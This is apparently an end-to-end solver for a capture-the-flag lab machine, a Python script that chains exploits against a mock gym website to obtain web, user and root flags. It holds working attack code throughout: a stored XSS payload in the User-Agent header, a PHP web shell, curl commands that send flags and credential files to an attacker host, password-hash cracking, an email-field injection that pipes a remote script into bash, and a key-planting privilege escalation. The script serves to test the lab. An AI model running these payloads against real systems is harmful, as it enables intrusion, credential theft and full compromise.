#!/usr/bin/env python3
"""Independent non-root player for the full IronPulse Web -> User -> Root path."""
import base64
import ftplib
import http.server
import io
import json
import os
import re
import ssl
import shlex
import subprocess
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path

BASE = "http://target"
EXPECTED = {
    "web": os.environ["EXPECTED_WEB_FLAG"],
    "user": os.environ["EXPECTED_USER_FLAG"],
    "root": os.environ["EXPECTED_ROOT_FLAG"],
}
CALLBACK_PORT = 9090
ROOT_KEY_COMMENT = "ttp-crossfit-e2e"
received = {}
events = {
    "portal": threading.Event(),
    "portal_error": threading.Event(),
    "portal_started": threading.Event(),
    "portal_get": threading.Event(),
    "portal_post": threading.Event(),
    "web": threading.Event(),
    "ansible": threading.Event(),
    "dbconfig": threading.Event(),
    "runtime": threading.Event(),
    "stage": threading.Event(),
}
stage_meta = {}
db_credentials = {}


class Callback(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        parsed = urllib.parse.urlsplit(self.path)
        query = urllib.parse.parse_qs(parsed.query)
        if parsed.path == "/portal-created":
            events["portal"].set()
        elif parsed.path == "/portal-error":
            stage_meta["portal_error_stage"] = query.get("stage", ["unknown"])[0]
            stage_meta["portal_error"] = query.get("reason", ["unspecified"])[0]
            events["portal_error"].set()
        elif parsed.path == "/portal-started":
            events["portal_started"].set()
        elif parsed.path == "/portal-get":
            stage_meta["portal_get_status"] = query.get("status", ["unknown"])[0]
            events["portal_get"].set()
        elif parsed.path == "/portal-post":
            stage_meta["portal_post_status"] = query.get("status", ["unknown"])[0]
            events["portal_post"].set()
        elif parsed.path == "/root-stage.sh":
            body = make_root_stage_script().encode()
            self.send_response(200)
            self.send_header("Content-Type", "text/x-shellscript")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
            return
        elif parsed.path == "/stage-ready":
            stage_meta["next"] = int(query.get("next", ["0"])[0])
            stage_meta["hash"] = query.get("hash", [""])[0]
            events["stage"].set()
        self.send_response(204)
        self.end_headers()

    def do_POST(self):
        length = int(self.headers.get("Content-Length", "0"))
        body = self.rfile.read(length)
        key = urllib.parse.urlsplit(self.path).path.lstrip("/")
        received[key] = body
        if key in events:
            events[key].set()
        self.send_response(204)
        self.end_headers()

    def log_message(self, *_):
        pass


def make_root_stage_script():
    public_key_fields = Path("/tmp/ttp-crossfit-key.pub").read_text(encoding="utf-8").strip().split()
    if len(public_key_fields) < 2 or public_key_fields[0] != "ssh-ed25519":
        raise AssertionError("The generated root key is not a valid Ed25519 public key")
    key_type, key_blob = public_key_fields[:2]
    db_user = shlex.quote(db_credentials["user"])
    db_password = shlex.quote(db_credentials["password"])
    return f"""#!/bin/bash
set -eu
while [ "$(date +%S)" -lt 5 ]; do sleep 0.2; done
read -r next_ts rand_num < <(python3 -c 'import ctypes,time; n=int(time.time()); target=n-n%60+62; c=ctypes.CDLL(None); c.srand.argtypes=[ctypes.c_uint]; c.srand(target); c.rand.restype=ctypes.c_int; print(target,c.rand())')
id=223
digest=$(printf '%s' "$rand_num$id" | md5sum | cut -d' ' -f1)
ln -sfn /root/.ssh/authorized_keys "/var/local/$digest"
MYSQL_PWD={db_password} mysql --protocol=socket -u {db_user} crossfit -e "INSERT INTO messages (id,name,email,message) VALUES ($id,'{key_type}','{ROOT_KEY_COMMENT}','{key_blob}')"
curl -fsS "http://attacker:{CALLBACK_PORT}/stage-ready?next=$next_ts&hash=$digest" >/dev/null
"""


def send(path, data=None, headers=None, timeout=20):
    request = urllib.request.Request(BASE + path, data=data, headers=headers or {})
    with urllib.request.urlopen(request, timeout=timeout) as response:
        return response.status, response.read()


def wait_for(event, label, timeout=90):
    if not event.wait(timeout):
        raise AssertionError("Timed out waiting for " + label)


def submit_review(user_agent, message):
    data = urllib.parse.urlencode({
        "name": "Training Member",
        "email": "member@example.test",
        "phone": "",
        "message": message,
    }).encode()
    status, body = send(
        "/blog-single.php",
        data,
        {
            "Host": "gym.trytopwn.test",
            "User-Agent": user_agent,
            "Content-Type": "application/x-www-form-urlencoded",
        },
    )
    assert status == 200
    return body.decode("utf-8", "replace")


def ftp_upload(username, password, directory, filename, content):
    context = ssl._create_unverified_context()
    ftp = ftplib.FTP_TLS(context=context, timeout=20)
    ftp.connect("target", 21)
    ftp.login(username, password)
    ftp.prot_p()
    ftp.cwd(directory)
    ftp.storbinary("STOR " + filename, io.BytesIO(content))
    ftp.quit()


def ssh_run(user, password, command, timeout=25):
    result = subprocess.run(
        [
            "sshpass", "-p", password, "ssh",
            "-o", "StrictHostKeyChecking=no",
            "-o", "UserKnownHostsFile=/dev/null",
            "-o", "PreferredAuthentications=password",
            "-o", "PubkeyAuthentication=no",
            "-o", "ConnectTimeout=8",
            "-o", "LogLevel=ERROR",
            user + "@target", command,
        ],
        text=True,
        capture_output=True,
        timeout=timeout,
    )
    if result.returncode != 0:
        raise AssertionError("SSH command failed: " + result.stderr[-600:])
    return result.stdout


def crack_hank_password(hash_value):
    formats = subprocess.run(
        ["/usr/local/share/john/john", "--list=formats"],
        text=True,
        capture_output=True,
        timeout=10,
        check=False,
    )
    supported_formats = set(formats.stdout.replace(",", " ").split())
    if formats.returncode != 0 or "sha512crypt" not in supported_formats:
        raise AssertionError(
            "The attacker image must provide John Jumbo with sha512crypt support; "
            + formats.stdout[-500:] + formats.stderr[-500:]
        )

    hash_file = Path("/tmp/hank.hash")
    pot_file = Path("/tmp/john.pot")
    hash_file.write_text("hank:" + hash_value + chr(10), encoding="utf-8")
    crack = subprocess.run(
        [
            "/usr/local/share/john/john", "--format=sha512crypt", "--wordlist=/opt/wordlist.txt",
            "--pot=" + str(pot_file), str(hash_file),
        ],
        text=True,
        capture_output=True,
        timeout=30,
        check=False,
    )
    shown_result = subprocess.run(
        [
            "/usr/local/share/john/john", "--show", "--format=sha512crypt",
            "--pot=" + str(pot_file), str(hash_file),
        ],
        text=True,
        capture_output=True,
        timeout=15,
        check=False,
    )
    match = re.search(r"^hank:([^:]+)(?::|$)", shown_result.stdout, re.M)
    if not match:
        raise AssertionError(
            "The provisioning SHA-512-crypt hash did not crack with the test wordlist. "
            + f"john exit={crack.returncode}; stdout={crack.stdout[-500:]}; stderr={crack.stderr[-500:]}; "
            + f"show exit={shown_result.returncode}; stdout={shown_result.stdout[-500:]}; "
            + f"stderr={shown_result.stderr[-500:]}"
        )
    return match.group(1)


def wait_until_after_minute_boundary():
    while int(time.time()) % 60 < 5:
        time.sleep(0.25)


def main():
    if any(not re.fullmatch(r"TTP\{[a-z2-7]{16}\}", value) for value in EXPECTED.values()):
        raise SystemExit("Expected Flag format is invalid")

    server = http.server.ThreadingHTTPServer(("0.0.0.0", CALLBACK_PORT), Callback)
    threading.Thread(target=server.serve_forever, daemon=True).start()

    print("[1/8] Verify the public business and normal routes", flush=True)
    status, home = send("/")  # default first VirtualHost: same behavior as public IP:80 entry
    assert status == 200 and b"IRONPULSE" in home
    for path, marker in (
        ("/about.php", b"Training is a practice"),
        ("/classes.php", b"Foundations"),
        ("/schedule.php", b"Consistency beats intensity"),
        ("/trainers.php", b"Jordan Hale"),
        ("/blog.php", b"Notes from the floor"),
        ("/gallery.php", b"Inside IronPulse"),
        ("/contact.php", b"Send a message"),
        ("/jointheclub.php", b"Get club updates"),
    ):
        _, page = send(path, headers={"Host": "gym.trytopwn.test"})
        assert marker in page, "Business route did not render: " + path

    contact_data = urllib.parse.urlencode({
        "name": "E2E Member",
        "email": "contact-e2e@example.test",
        "subject": "First session",
        "message": "Please send the current induction times.",
    }).encode()
    _, contact_body = send("/contact.php", contact_data, {
        "Host": "gym.trytopwn.test",
        "Content-Type": "application/x-www-form-urlencoded",
    })
    assert b"message has been saved" in contact_body

    join_data = urllib.parse.urlencode({"email": "join-e2e@example.test"}).encode()
    _, join_body = send("/jointheclub.php", join_data, {
        "Host": "gym.trytopwn.test",
        "Content-Type": "application/x-www-form-urlencoded",
    })
    assert b"You are on the club update list" in join_body

    normal_comment = urllib.parse.urlencode({
        "name": "E2E Member",
        "email": "member-e2e@example.test",
        "phone": "",
        "message": "A useful note about the Saturday session.",
    }).encode()
    _, comment_body = send("/blog-single.php", normal_comment, {
        "Host": "gym.trytopwn.test",
        "User-Agent": "IronPulse-E2E-Normal",
        "Content-Type": "application/x-www-form-urlencoded",
    })
    assert b"comment has been added" in comment_body
    _, article_after_comment = send("/blog-single.php", headers={"Host": "gym.trytopwn.test"})
    assert b"A useful note about the Saturday session." in article_after_comment

    for internal_host in ("ftp.trytopwn.test", "development-test.trytopwn.test"):
        try:
            send("/", headers={"Host": internal_host})
            raise AssertionError("An internal virtual host was reachable directly: " + internal_host)
        except urllib.error.HTTPError as error:
            assert error.code == 403, (internal_host, error.code)

    print("[2/8] Trigger the real local Chromium reviewer and create an FTP account through credentialed CORS", flush=True)
    first_ua = (
        "IronPulseReview <script>"
        "fetch('http://attacker:9090/portal-started',{mode:'no-cors'});"
        "let stage='portal-get';"
        "fetch('http://ftp.trytopwn.test/accounts/create',{credentials:'include'})"
        ".then(r=>{fetch('http://attacker:9090/portal-get?status='+r.status,{mode:'no-cors'});"
        "return r.text();}).then(t=>{"
        "const d=new DOMParser().parseFromString(t,'text/html');"
        "const token=d.querySelector('input[name=_token]').value;"
        "const b=new URLSearchParams({username:'ttp-review',pass:'ReviewAccess-2026!',_token:token});"
        "stage='portal-post';"
        "return fetch('http://ftp.trytopwn.test/accounts/store.php',{method:'POST',credentials:'include',"
        "headers:{'Content-Type':'application/x-www-form-urlencoded'},body:b.toString(),redirect:'manual'})"
        ".then(r=>{fetch('http://attacker:9090/portal-post?status='+r.status+'&type='+r.type,{mode:'no-cors'});"
        "if(r.type!=='opaqueredirect'&&!r.ok)throw new Error('account create HTTP '+r.status);return r;});"
        "}).then(()=>fetch('http://attacker:9090/portal-created',{mode:'no-cors'}))"
        ".catch(e=>fetch('http://attacker:9090/portal-error?stage='+encodeURIComponent(stage)"
        "+'&reason='+encodeURIComponent(String(e)),{mode:'no-cors'}));"
        "</script>"
    )
    confirmation = submit_review(first_ua, "<script>review requested</script>")
    assert "security report" in confirmation.lower()
    if not events["portal_started"].wait(30):
        raise AssertionError("Administrator browser did not execute the report script")
    if not events["portal"].wait(90):
        raise AssertionError(
            "Administrator browser portal action failed at "
            + stage_meta.get("portal_error_stage", "unknown")
            + "; GET=" + stage_meta.get("portal_get_status", "no response")
            + "; POST=" + stage_meta.get("portal_post_status", "no response")
            + "; error=" + stage_meta.get("portal_error", "no callback received")
        )

    print("[3/8] Authenticate to real explicit FTPS and upload a PHP file into the local development vhost", flush=True)
    ftp_upload(
        "ttp-review",
        "ReviewAccess-2026!",
        "development-test",
        "review.php",
        b"<?php if (isset($_GET['cmd'])) { system($_GET['cmd']); } ?>",
    )

    print("[4/8] Use a second browser review to execute the uploaded PHP as www-data", flush=True)
    command = (
        "if [ -r /opt/crossfit/scripts/entrypoint.sh ] || "
        "[ -r /opt/crossfit/scripts/healthcheck.sh ] || "
        "[ -r /opt/crossfit/sql/init.sql ] || "
        "[ -r /opt/crossfit/bot/review.py ] || "
        "[ -r /opt/crossfit/flags/root.txt ] || "
        "[ -r /opt/crossfit/flags/user.txt ] || "
        "[ -r /opt/crossfit/flags/web.txt ] || "
        "[ -e /opt/crossfit/SOURCE-LOCK.md ]; then printf 'leak'; "
        "else printf 'clean'; fi | "
        "curl -fsS --data-binary @- http://attacker:9090/runtime; "
        "curl -fsS --data-binary @/opt/ironpulse/flags/web.txt http://attacker:9090/web; "
        "curl -fsS --data-binary @/etc/ansible/playbooks/adduser_hank.yml http://attacker:9090/ansible; "
        "curl -fsS --data-binary @/var/www/gym/db.php http://attacker:9090/dbconfig"
    )
    js = (
        "<script>fetch('http://development-test.trytopwn.test/review.php?cmd='"
        "+encodeURIComponent(" + json.dumps(command) + "),{mode:'no-cors'}).catch(()=>{});</script>"
    )
    submit_review("IronPulseReview " + js, "<script>please review this request</script>")
    for name in ("web", "ansible", "dbconfig", "runtime"):
        wait_for(events[name], "the uploaded PHP callback " + name)
    assert received["runtime"].decode().strip() == "clean", "www-data can read an internal build or seed artifact"
    assert received["web"].decode().strip() == EXPECTED["web"]
    ansible_text = received["ansible"].decode("utf-8", "replace")
    hash_match = re.search(r"password:\s*'(\$6\$[^']+)'", ansible_text)
    assert hash_match, "Provisioning file did not disclose the expected password hash"
    dbconfig = received["dbconfig"].decode("utf-8", "replace")
    db_match = re.search(r"new mysqli\('localhost', '([^']+)', '([^']+)'", dbconfig)
    assert db_match, "Database connection details were not present in the PHP config"
    db_user, db_password = db_match.groups()
    db_credentials.update({"user": db_user, "password": db_password})

    print("[5/8] Crack the real SHA-512-crypt provisioning hash and retrieve the User Flag over SSH", flush=True)
    hank_password = crack_hank_password(hash_match.group(1))
    user_flag = ssh_run("hank", hank_password, "cat /home/hank/user.txt").strip()
    assert user_flag == EXPECTED["user"]
    ssh_run(
        "hank",
        hank_password,
        "test ! -r /opt/crossfit/scripts/entrypoint.sh && "
        "test ! -r /opt/crossfit/scripts/healthcheck.sh && "
        "test ! -r /opt/crossfit/sql/init.sql && "
        "test ! -r /opt/crossfit/bot/review.py && "
        "test ! -r /opt/crossfit/flags/root.txt && "
        "test ! -r /opt/crossfit/flags/user.txt && "
        "test ! -r /opt/crossfit/flags/web.txt && "
        "test ! -e /opt/crossfit/SOURCE-LOCK.md",
    )
    account_config = ssh_run(
        "hank",
        hank_password,
        "cat /etc/pam.d/vsftpd; printf '\\n--DB--\\n'; cat /var/www/gym/db.php",
    )
    ftp_password_match = re.search(r"passwd=([^ ]+)\s+host=localhost", account_config)
    assert ftp_password_match, "PAM configuration did not expose the FTP service credential"

    print("[6/8] Upload a real newsletter message and insert a database-controlled recipient", flush=True)
    wait_until_after_minute_boundary()
    ftp_upload(
        "ftpadm",
        ftp_password_match.group(1),
        "messages",
        "weekly-update.txt",
        b"IronPulse weekly training update. Please review the schedule before your next session.\n",
    )
    email = '--wrong || bash -c "curl -fsS http://attacker:9090/root-stage.sh | bash"'
    sql = "INSERT INTO users (email) VALUES ('" + email.replace("\\", "\\\\").replace("'", "\\'") + "');"
    encoded = base64.b64encode(sql.encode()).decode()
    remote = "printf '%s' '" + encoded + "' | base64 -d | MYSQL_PWD=" + shlex.quote(db_password) + " mysql -u " + shlex.quote(db_user) + " crossfit"
    ssh_run("hank", hank_password, remote)

    print("[7/8] Verify the real php-shellcommand 1.6.0 command execution as isaac and stage the privileged archive write", flush=True)
    key_path = Path("/tmp/ttp-crossfit-key")
    subprocess.run(
        ["ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-C", ROOT_KEY_COMMENT, "-f", str(key_path)],
        check=True,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )
    public_key_line = key_path.with_suffix(".pub").read_text(encoding="utf-8").strip()
    public_key_fields = public_key_line.split()
    if len(public_key_fields) < 2 or public_key_fields[0] != "ssh-ed25519":
        raise AssertionError("ssh-keygen did not produce an Ed25519 public key")
    Path("/tmp/ttp-crossfit-key.pub").write_text(public_key_line + "\\n", encoding="utf-8")
    authorized_keys_candidate = Path("/tmp/ttp-crossfit-authorized_keys")
    authorized_keys_candidate.write_text(
        f"{public_key_fields[0]} {public_key_fields[1]} {ROOT_KEY_COMMENT}\\n",
        encoding="utf-8",
    )
    subprocess.run(
        ["ssh-keygen", "-lf", str(authorized_keys_candidate)],
        check=True,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.PIPE,
        text=True,
    )
    wait_for(events["stage"], "the scheduled newsletter command execution as isaac", timeout=100)
    next_run = stage_meta["next"]
    assert next_run > int(time.time()) - 1
    while time.time() < next_run + 3:
        time.sleep(0.5)

    print("[8/8] Authenticate as root with the key written by the real root cron and retrieve the Root Flag", flush=True)
    root_flag = None
    deadline = time.time() + 20
    while time.time() < deadline:
        result = subprocess.run(
            [
                "ssh", "-i", str(key_path),
                "-o", "StrictHostKeyChecking=no",
                "-o", "UserKnownHostsFile=/dev/null",
                "-o", "IdentitiesOnly=yes",
                "-o", "PreferredAuthentications=publickey",
                "-o", "PasswordAuthentication=no",
                "-o", "ConnectTimeout=5",
                "-o", "LogLevel=ERROR",
                "root@target", "cat /root/root.txt",
            ],
            text=True,
            capture_output=True,
            timeout=10,
        )
        if result.returncode == 0:
            root_flag = result.stdout.strip()
            break
        time.sleep(2)
    assert root_flag == EXPECTED["root"], "Root key authentication or Root Flag retrieval failed"
    print("PASS: stored browser XSS -> CORS/CSRF -> FTPS upload -> Web Flag -> password recovery -> SSH User -> real PHP argument injection -> root archive symlink -> SSH Root", flush=True)
    server.shutdown()


if __name__ == "__main__":
    main()
